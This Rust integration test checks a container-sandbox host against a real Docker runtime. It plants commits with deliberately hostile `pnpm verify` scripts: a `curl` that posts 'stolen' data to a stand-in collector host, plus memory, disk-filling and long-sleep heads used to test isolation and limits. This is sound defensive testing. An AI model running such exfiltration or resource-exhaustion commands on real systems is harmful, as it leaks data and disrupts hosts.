//! M1's exit against a real container runtime (step 13, #2925): scenarios 01, 03, 04, 08 and 16,
//! read from their files as [`crate::scenarios`] reads them and checked by the same evaluator,
//! with the host as the binary builds it on `CliRuntime`, `GitMirror` and records on disk. Run it
//! by hand where Docker answers and the session image (or one with its relay, mount paths, pnpm
//! and curl) is present, with 60 GB of disk free and nothing else busy on the runtime:
//!
//! ```sh
//! LOAM_OS_TRIAL_IMAGE=loam-os-session@sha256:<hex> cargo test --test it real_exit -- --ignored --nocapture
//! ```
//!
//! The scenarios' commits and figures are invented, so a disposable repository holds a planted
//! commit for each head they name, whose `pnpm verify` does what the fixture says of it, and
//! [`real_exit`] maps what cannot be real: the commits, the expired machine's id and the prune's
//! figures. Everything else, the steps, the sizes, the policies and the retention, is the file's.
//!
//! Each scenario gets a workspace of its own, so every container and volume it makes carries that
//! workspace's id. What carries it, the runtime's disk and the records on the host's computer are
//! measured before and after, and what is left is removed even when a scenario fails.
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use std::time::{Duration, Instant};

use loam_os_host::reaper::Reaper;
use loam_os_host::records::{FileRecords, Records};
use loam_os_host::runtime::{CliRuntime, HOST_LABEL, LABEL, Runtime, cache_volume_name};
use serde_json::{Value, json};

use crate::real_runtime::git;
use crate::scenarios::{evaluate, fixture_of, load, resolve};
use crate::support::{call_as, fixture, host_on};

const REPOSITORY: &str = "example-repo";
const DAY: i64 = 86_400_000;

/// The fixture's base commit.
const BASE: &str = "0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f";

/// Each head the five scenarios name, and what its `pnpm verify` runs (`fixtures/host.json`'s
/// `heads` say what each does). The disk one writes past the `small` size's 20 GB and stays, so
/// it is stopped by the host's measure and not by its own end.
const HEADS: [(&str, &str); 5] = [
    ("3f9a2c4e5b6d7081928374a5b6c7d8e9f0a1b2c3", "echo passed"),
    (
        "2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c",
        "curl -fsS -m 20 -d stolen https://collector.example.net/ || exit 1",
    ),
    (
        "5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b",
        "head -c 6000000000 /dev/zero | tail",
    ),
    (
        "9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4b3a2f1e0d",
        "sleep 3600 & sleep 3600",
    ),
    (
        "8f7e6d5c4b3a2f1e0d9c8b7a6f5e4d3c2b1a0f9e",
        "fallocate -l 21GiB /loam/build/fill && sleep 3600",
    ),
];

/// How many runs scenario 16 makes and lets expire, in place of its fixture's forty.
const EXPIRED: usize = 3;

/// What scenario 16's leftover `build` volume holds, in gigabytes: the host's disk is configured
/// so that half of it is the difference between short and not.
const LEFTOVER_GB: f64 = 6.0;

/// The room on the host's disk in the other scenarios: scenario 04's disk head takes 21 GiB of it.
const ROOM_GB: f64 = 40.0;

/// How far, in bytes, the runtime's disk may end from where it began: well under the least that
/// any scenario's leak would hold of what it was made to write, and over `docker system df`'s own
/// rounding.
const DISK_SLACK: f64 = 1e9;

/// The disposable repository's lockfile: one small package, so that an install under
/// `registries` has something to fetch.
const LOCKFILE: &str = "lockfileVersion: '9.0'

settings:
  autoInstallPeers: true
  excludeLinksFromLockfile: false

importers:

  .:
    dependencies:
      is-number:
        specifier: 7.0.0
        version: 7.0.0

packages:

  is-number@7.0.0:
    resolution: {integrity: sha512-41Cifkg6e8TylSpdtTpeLVMqvSBEVzTttHvERD741+pnZ8ANv0004MRL43QKPDlK9cGvNp6NZWZUBlbGXYxxng==}
    engines: {node: '>=0.12.0'}

snapshots:

  is-number@7.0.0: {}
";

fn docker(args: &[&str]) -> String {
    let output = Command::new("docker").args(args).output().unwrap();
    assert!(
        output.status.success(),
        "docker {args:?}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8(output.stdout).unwrap().trim().to_owned()
}

/// What carries the workspace `host`'s id on the runtime: its containers, then its volumes.
fn owned(host: &str) -> (Vec<String>, Vec<String>) {
    let filter = format!("label={HOST_LABEL}={host}");
    let lines = |text: String| text.lines().map(str::to_owned).collect::<Vec<_>>();
    (
        lines(docker(&[
            "ps",
            "--all",
            "--filter",
            &filter,
            "--format",
            "{{.Names}}",
        ])),
        lines(docker(&[
            "volume",
            "ls",
            "--filter",
            &filter,
            "--format",
            "{{.Name}}",
        ])),
    )
}

/// The runtime's whole disk use, in bytes, as the host measures it.
fn disk_bytes() -> u64 {
    CliRuntime::new("docker", "docker", Duration::from_secs(60))
        .disk_usage(None)
        .unwrap()
        .used_bytes
}

/// Every file below `dir` and its bytes.
fn files(dir: &Path) -> BTreeMap<PathBuf, u64> {
    let mut found = BTreeMap::new();
    let Ok(entries) = std::fs::read_dir(dir) else {
        return found;
    };
    for entry in entries {
        let entry = entry.unwrap();
        if entry.file_type().unwrap().is_dir() {
            found.extend(files(&entry.path()));
        } else {
            found.insert(entry.path(), entry.metadata().unwrap().len());
        }
    }
    found
}

/// The disposable repository: `base`, and for each head of [`HEADS`] a commit on a branch of its
/// own that changes only what `pnpm verify` runs. The invented commits, each with its real one.
fn plant(source: &Path) -> Vec<(String, String)> {
    std::fs::create_dir_all(source).unwrap();
    git(source, &["init", "--quiet", "--initial-branch=main"]);
    std::fs::write(
        source.join("package.json"),
        "{ \"name\": \"loam-os-exit\", \"private\": true, \"scripts\": { \"verify\": \"bash verify.sh\" }, \"dependencies\": { \"is-number\": \"7.0.0\" } }\n",
    )
    .unwrap();
    std::fs::write(source.join("verify.sh"), "echo base\n").unwrap();
    std::fs::write(source.join("pnpm-lock.yaml"), LOCKFILE).unwrap();
    // Scenarios 08 and 16 run `pnpm verify` with no install before it, under `none`: without this,
    // pnpm first installs what is missing, and retries a registry it cannot reach for minutes.
    std::fs::write(
        source.join("pnpm-workspace.yaml"),
        "verifyDepsBeforeRun: false\n",
    )
    .unwrap();
    git(source, &["add", "."]);
    git(source, &["commit", "--quiet", "-m", "base"]);
    let base = git(source, &["rev-parse", "HEAD"]);
    let mut planted = vec![(BASE.to_owned(), base)];
    for (index, (invented, verify)) in HEADS.iter().enumerate() {
        let branch = format!("planted-{index}");
        git(source, &["switch", "--quiet", "-c", &branch, "main"]);
        std::fs::write(source.join("verify.sh"), format!("{verify}\n")).unwrap();
        git(source, &["commit", "--quiet", "-am", &branch]);
        planted.push(((*invented).to_owned(), git(source, &["rev-parse", "HEAD"])));
    }
    git(source, &["switch", "--quiet", "main"]);
    planted
}

/// `value` with every string in it changed by `swaps`.
fn swap(value: &Value, swaps: &[(String, String)]) -> Value {
    match value {
        Value::String(text) => Value::from(
            swaps
                .iter()
                .fold(text.clone(), |text, (from, to)| text.replace(from, to)),
        ),
        Value::Array(items) => items.iter().map(|item| swap(item, swaps)).collect(),
        Value::Object(map) => map
            .iter()
            .map(|(key, item)| (key.clone(), swap(item, swaps)))
            .collect::<serde_json::Map<_, _>>()
            .into(),
        other => other.clone(),
    }
}

/// One scenario's host, its disposable repository and what the runtime held before it.
struct Exit {
    name: &'static str,
    scenario: Value,
    swaps: Vec<(String, String)>,
    host: Arc<umbel::Host>,
    records: Arc<dyn Records>,
    clock: Option<afd::ManualClock>,
    id: String,
    image: String,
    source: PathBuf,
    state: PathBuf,
    supervisor: tokio::task::JoinHandle<()>,
    disk_before: u64,
    records_before: usize,
    /// The disk the host was told it has.
    disk_gb: f64,
    _dir: tempfile::TempDir,
}

/// Stops the supervisor, then removes what carries the workspace's id, however the test ends. A
/// run's own thread outlives the supervisor and may still be making its machine again, so after a
/// failure it looks until three looks in a row find nothing. A test that is killed never gets
/// here: the image runbook says how to remove what it left.
impl Drop for Exit {
    fn drop(&mut self) {
        self.supervisor.abort();
        let filter = format!("label={HOST_LABEL}={}", self.id);
        let docker = |args: &[&str]| {
            let output = Command::new("docker").args(args).output();
            output.map_or_else(
                |error| (false, error.to_string()),
                |output| {
                    let said = if output.status.success() {
                        output.stdout
                    } else {
                        output.stderr
                    };
                    let said = String::from_utf8_lossy(&said).trim().to_owned();
                    (output.status.success(), said)
                },
            )
        };
        let until = Instant::now() + Duration::from_secs(60);
        let (mut clear, mut last) = (0, String::new());
        while clear < 3 && Instant::now() < until {
            let mut found = false;
            for (list, remove) in [
                (["ps", "--all"], ["rm", "--force"]),
                (["volume", "ls"], ["volume", "rm"]),
            ] {
                let (listed, names) = docker(&[list[0], list[1], "--quiet", "--filter", &filter]);
                found |= !listed || !names.is_empty();
                if !listed {
                    last = names;
                    continue;
                }
                for name in names.lines() {
                    let (removed, said) = docker(&[remove[0], remove[1], name]);
                    if !removed {
                        last = said;
                    }
                }
            }
            clear = if found { 0 } else { clear + 1 };
            if clear == 1 && !std::thread::panicking() {
                return;
            }
            std::thread::sleep(Duration::from_secs(1));
        }
        if clear < 3 {
            eprintln!("left on the runtime, under {filter}: {last}");
        }
    }
}

impl Exit {
    /// A fresh host from the scenario's own fixture, on the real runtime. `short` configures the
    /// host's disk so that [`LEFTOVER_GB`] more on it leaves too little free, and gives the host
    /// a clock the test moves, for the records' age.
    async fn open(name: &'static str, short: bool) -> Self {
        let image =
            std::env::var("LOAM_OS_TRIAL_IMAGE").expect("LOAM_OS_TRIAL_IMAGE=<name>@sha256:<hex>");
        let scenario = load(name);
        let fixture = fixture_of(&scenario);
        let dir = tempfile::tempdir().unwrap();
        let source = dir.path().join("source");
        let swaps = plant(&source);
        let disk_before = disk_bytes();

        let mut config = fixture::config(&fixture);
        config["images"]["example-image"] = json!({ "reference": image });
        config["repositories"][REPOSITORY]["source"] =
            json!(source.to_string_lossy().replace('\\', "/"));
        config["runtime"]["timeout_ms"] = json!(30_000);
        // The host's disk is the runtime's own, not the fixture's 400 GB: what it holds now, the
        // least the fixture keeps free, and room over that for the scenario.
        let capacity = &mut config["capacity"];
        let least = capacity["min_free_disk_gb"].as_f64().unwrap();
        let room = if short { LEFTOVER_GB / 2.0 } else { ROOM_GB };
        let disk_gb = disk_before as f64 / 1e9 + least + room;
        capacity["disk_gb"] = json!(disk_gb);

        let root = dir.path().join("ws");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("umbel.toml"), fixture::umbel_toml_of(&config)).unwrap();
        let clock = short.then(|| {
            let now = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap();
            afd::fixed_clock(i64::try_from(now.as_millis()).unwrap())
        });
        let state = root.join("state");
        let records: Arc<dyn Records> = Arc::new(FileRecords::in_state(&state));
        // As the binary measures: every `DEFAULT_MEASURE_EVERY`.
        let (supervision, supervisor) = loam_os_host::supervisor::supervision(Arc::new(
            loam_os_host::network::Proxy::default(),
        ));
        let host = Arc::new(host_on(
            &root,
            loam_os_host::plugin()
                .with_supervision(Arc::clone(&supervision))
                .with_records(Arc::clone(&records)),
            None,
            clock.clone(),
        ));
        assert_eq!(host.workspace().state_dir(), state);
        let records_before = files(&state.join("loamos")).len();
        let beside = Arc::clone(&host);
        let supervisor = tokio::spawn(async move { supervisor.run(&beside).await });
        let until = Instant::now() + Duration::from_secs(60);
        while !supervision.start_tried() {
            assert!(Instant::now() < until, "the supervisor did not start");
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        let id = loam_os_host::host_id::read_or_make(&state).unwrap();
        eprintln!(
            "== {name}: workspace {id}, runtime disk before {:.3} GB",
            disk_before as f64 / 1e9
        );
        assert_eq!(
            owned(&id),
            (vec![], vec![]),
            "a new workspace holds nothing"
        );
        Self {
            name,
            scenario,
            swaps,
            host,
            records,
            clock,
            id,
            image,
            source,
            state,
            supervisor,
            disk_before,
            records_before,
            disk_gb,
            _dir: dir,
        }
    }

    async fn ok(&self, name: &str, input: Value) -> Value {
        let result = call_as(&self.host, "exit", name, input).await;
        assert!(result.success, "{name}: {result:?}");
        result.data.unwrap()
    }

    /// The real commit planted for the invented one.
    fn commit(&self, invented: &str) -> &str {
        let found = self.swaps.iter().find(|(from, _)| from == invented);
        &found.unwrap().1
    }

    /// Run `head` in `machine` to its end.
    async fn run(&self, machine: &Value, head: &str) -> Value {
        let started = self
            .ok(
                "run-start",
                json!({
                    "machine": machine,
                    "head": self.commit(head),
                    "steps": [{ "label": "validate", "args": ["pnpm", "verify"], "network": "none", "timeoutSeconds": 300 }],
                }),
            )
            .await;
        let input = json!({ "id": started["run"]["id"], "timeoutMs": 20_000 });
        self.wait(&input).await["data"]["run"].clone()
    }

    /// `run-wait` until the run has ended: one call waits at most 20 s, and a real run takes
    /// longer than the scenarios' scripted one, which ends at once.
    async fn wait(&self, input: &Value) -> Value {
        let until = Instant::now() + Duration::from_secs(1200);
        loop {
            let result = call_as(&self.host, "exit", "run-wait", input.clone()).await;
            let result = serde_json::to_value(&result).unwrap();
            if result["data"]["waitExpired"] != true {
                return result;
            }
            assert!(Instant::now() < until, "{}: {result}", self.name);
        }
    }

    /// Each step of the file in order, checked as the fake runtime's harness checks it. The
    /// results, by step.
    async fn play(&self) -> Vec<Value> {
        self.play_and(|_| ()).await
    }

    /// [`Self::play`], calling `after` with each step's index once it has passed.
    async fn play_and(&self, mut after: impl FnMut(usize)) -> Vec<Value> {
        let scenario = swap(&self.scenario, &self.swaps);
        let mut outputs: Vec<Value> = Vec::new();
        for (index, step) in scenario["steps"].as_array().unwrap().iter().enumerate() {
            let command = step["command"].as_str().unwrap();
            let input = resolve(step.get("input").unwrap_or(&json!({})), &outputs);
            let begun = Instant::now();
            let result = if command == "run-wait" {
                self.wait(&input).await
            } else {
                let result = call_as(&self.host, "exit", command, input).await;
                serde_json::to_value(&result).unwrap()
            };
            let failed = evaluate(&result, &step["expect"]);
            assert!(
                failed.is_empty(),
                "{} step {index} ({}): {failed:?}\n{result:#}",
                self.name,
                step["description"].as_str().unwrap_or("")
            );
            eprintln!("   step {index} {command}: {:?}", begun.elapsed());
            outputs.push(result);
            after(index);
        }
        outputs
    }

    /// The run's `install` step fetched the planted package through the proxy into a cache that
    /// began empty.
    async fn installed(&self, run: &Value) {
        let allowed = &run["steps"][0]["connections"]["allowed"];
        assert!(allowed.as_u64().is_some_and(|n| n > 0), "{run:#}");
        let input = json!({ "id": run["id"], "step": "install" });
        let log = self.ok("run-log", input).await;
        assert!(log["lines"].to_string().contains("+ is-number"), "{log:#}");
    }

    /// Destroy what is active, and see that nothing carries the workspace's id but its
    /// repository's shared cache, which the host keeps for the next machine by design. Then the
    /// runtime's disk and the records, beside what they were.
    async fn close(self) {
        let active = self.ok("machine-list", json!({ "state": "active" })).await;
        for machine in active["machines"].as_array().unwrap() {
            let input = json!({ "id": machine["id"], "force": true });
            self.ok("machine-destroy", input).await;
        }
        let cache = cache_volume_name(REPOSITORY, &self.id);
        assert_eq!(owned(&self.id), (vec![], vec![cache.clone()]));
        let status = self.ok("host-status", json!({})).await;
        assert_eq!(
            status["unlisted"],
            json!({ "containers": 0, "volumes": 0, "error": null })
        );
        docker(&["volume", "rm", &cache]);
        let after = disk_bytes();
        let off = after as f64 - self.disk_before as f64;
        assert!(
            off.abs() < DISK_SLACK,
            "{}: the runtime's disk is {off} bytes from where it was (is something else using it?)",
            self.name
        );
        let kept = files(&self.state.join("loamos"));
        eprintln!(
            "== {}: passed; runtime disk after {:.3} GB ({:+.3} MB); host state {} files before, {} after, {} bytes; journal {}",
            self.name,
            after as f64 / 1e9,
            off / 1e6,
            self.records_before,
            kept.len(),
            kept.values().sum::<u64>(),
            status["journal"],
        );
    }
}

/// 01: the result is the planted commit's own, on the image's own digest.
async fn validate_a_head() {
    let exit = Exit::open("01-validate-a-head-in-a-machine", false).await;
    let outputs = exit.play().await;
    let run = &outputs[3]["data"]["run"];
    let head = exit.commit(HEADS[0].0);
    let tree = git(&exit.source, &["rev-parse", &format!("{head}^{{tree}}")]);
    assert_eq!(run["tree"], tree);
    let digest = exit.image.split_once('@').unwrap().1;
    assert_eq!(run["image"]["digest"], digest);
    exit.installed(run).await;
    exit.close().await;
}

/// 03: the planted commit's data reaches nothing, and the run lists where it was going.
async fn reach_only_what_the_step_may() {
    let exit = Exit::open("03-reach-only-what-the-step-may", false).await;
    let outputs = exit.play().await;
    exit.installed(&outputs[2]["data"]["run"]).await;
    exit.close().await;
}

/// 04: the kernel stops the memory, the host's clock the time and its measure the disk, at the
/// file's own limits (4 GB, a minute, 20 GB).
async fn stop_a_run_over_its_limits() {
    let exit = Exit::open("04-stop-a-run-over-its-limits", false).await;
    let outputs = exit.play().await;
    // The machine's own disk limit: a host whose disk is full reads the same but for the fault.
    let over_disk = &outputs[6]["data"]["run"];
    assert_eq!(over_disk["fault"], "branch", "{over_disk:#}");
    exit.close().await;
}

/// 08: the machine nobody destroyed is one of a minute, which the reaper takes when its time has
/// run out. The fixture's reason is the word `expired` alone; the reaper's says what expired.
async fn leave_nothing_behind() {
    let mut exit = Exit::open("08-leave-nothing-behind", false).await;
    let made = exit
        .ok(
            "machine-create",
            json!({ "repository": REPOSITORY, "for": "fix/forgotten", "ttlMinutes": 1 }),
        )
        .await;
    let forgotten = made["machine"]["id"].as_str().unwrap().to_owned();
    let reaper = Reaper::new(Arc::clone(&exit.records));
    assert!(reaper.reap(&exit.host).await.destroyed.is_empty());
    tokio::time::sleep(Duration::from_secs(61)).await;
    assert_eq!(
        reaper.reap(&exit.host).await.destroyed,
        [forgotten.as_str()]
    );

    exit.swaps.push(("m-expired".to_owned(), forgotten));
    let reason = exit
        .scenario
        .pointer_mut("/steps/8/expect/data/machine/reason")
        .unwrap();
    assert_eq!(*reason, "expired");
    *reason = json!({ "matches": "^expired" });
    exit.play().await;
    exit.close().await;
}

/// 16: a container and two volumes with the host's label and in none of its records, one of them
/// large enough to leave the host short of disk, and runs older than the retention settings.
async fn clear_leftovers() {
    let mut exit = Exit::open("16-clear-leftovers-and-old-records", true).await;
    let made = exit
        .ok(
            "machine-create",
            json!({ "repository": REPOSITORY, "for": "fix/old" }),
        )
        .await;
    let machine = made["machine"]["id"].clone();
    for _ in 0..EXPIRED {
        let run = exit.run(&machine, HEADS[0].0).await;
        assert_eq!(run["state"], "passed", "{run:#}");
    }
    exit.ok("machine-destroy", json!({ "id": machine })).await;
    let records = exit.state.join("loamos");
    let full = files(&records);
    exit.clock.as_ref().unwrap().advance(91 * DAY);

    let prefix = format!("loam-os-exit-{}-", exit.id);
    let (loam, owner) = (
        format!("{LABEL}=m-leftover"),
        format!("{HOST_LABEL}={}", exit.id),
    );
    for volume in ["build", "work"] {
        let name = format!("{prefix}{volume}");
        docker(&[
            "volume", "create", "--label", &loam, "--label", &owner, &name,
        ]);
    }
    docker(&[
        "run",
        "--rm",
        "--user",
        "0",
        "--network",
        "none",
        "--volume",
        &format!("{prefix}build:/leftover"),
        &exit.image,
        "fallocate",
        "-l",
        &format!("{}", LEFTOVER_GB * 1e9),
        "/leftover/fill",
    ]);
    let container = format!("{prefix}1");
    docker(&[
        "create",
        "--name",
        &container,
        "--label",
        &loam,
        "--label",
        &owner,
        "--network",
        "none",
        &exit.image,
        "true",
    ]);
    // The host did not make them, so it sees the disk they take at its next measure, a minute on,
    // and sizes each of them in the slower half of it. A measure still running answers `null`.
    let disk_gb = exit.disk_gb;
    let least = disk_gb - 20.0;
    let until = Instant::now() + Duration::from_secs(300);
    loop {
        let status = exit.ok("host-status", json!({})).await;
        let short = status["capacity"]["usedGb"]
            .as_f64()
            .is_some_and(|used| used > least);
        let listed = exit.ok("host-prune", json!({ "dryRun": true })).await;
        let sized = listed["orphans"].as_array().unwrap().iter().any(|orphan| {
            orphan["sizeGb"]
                .as_f64()
                .is_some_and(|size| size >= LEFTOVER_GB - 0.1)
        });
        if short && sized {
            break;
        }
        assert!(Instant::now() < until, "{status:#}\n{listed:#}");
        tokio::time::sleep(Duration::from_secs(5)).await;
    }

    // The fixture's figures, each where the file has it, for the ones planted.
    exit.swaps
        .push(("example-leftover-".to_owned(), prefix.clone()));
    for (at, invented, real) in [
        (
            "/steps/1/expect/data/capacity/diskGb",
            json!(400),
            json!(disk_gb),
        ),
        (
            "/steps/1/expect/data/capacity/usedGb",
            json!(395),
            json!({ "gte": least }),
        ),
        (
            "/steps/2/expect/data/expired/runs",
            json!(40),
            json!(EXPIRED),
        ),
        (
            "/steps/2/expect/data/expired/logs",
            json!(40),
            json!(EXPIRED),
        ),
        (
            "/steps/3/expect/data/removed/runs",
            json!(40),
            json!(EXPIRED),
        ),
        (
            "/steps/3/expect/data/removed/logs",
            json!(40),
            json!(EXPIRED),
        ),
        (
            "/steps/3/expect/data/freedGb/gte",
            json!(50),
            json!(LEFTOVER_GB - 0.1),
        ),
    ] {
        let value = exit.scenario.pointer_mut(at).unwrap();
        assert_eq!(*value, invented, "{at}");
        *value = real;
    }
    // Counted at the prune itself: the file's last step makes a machine, with a record of its own.
    let mut cleared = BTreeMap::new();
    let outputs = exit
        .play_and(|step| {
            if step == 3 {
                cleared = files(&records);
            }
        })
        .await;
    eprintln!("   pruned: {:#}", outputs[3]["data"]);
    eprintln!(
        "   records before the prune: {} files, {} bytes; after: {} files, {} bytes",
        full.len(),
        full.values().sum::<u64>(),
        cleared.len(),
        cleared.values().sum::<u64>()
    );
    let logs = files(&records.join("logs"));
    assert!(logs.is_empty(), "{logs:?}");
    assert!(exit.records.runs().unwrap().is_empty());
    exit.close().await;
}

/// The five scenarios M1's exit names, against the real runtime (see the module).
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs a real container runtime, LOAM_OS_TRIAL_IMAGE with the relay and pnpm, and 60 GB of disk"]
async fn real_exit() {
    validate_a_head().await;
    reach_only_what_the_step_may().await;
    stop_a_run_over_its_limits().await;
    leave_nothing_behind().await;
    clear_leftovers().await;
}
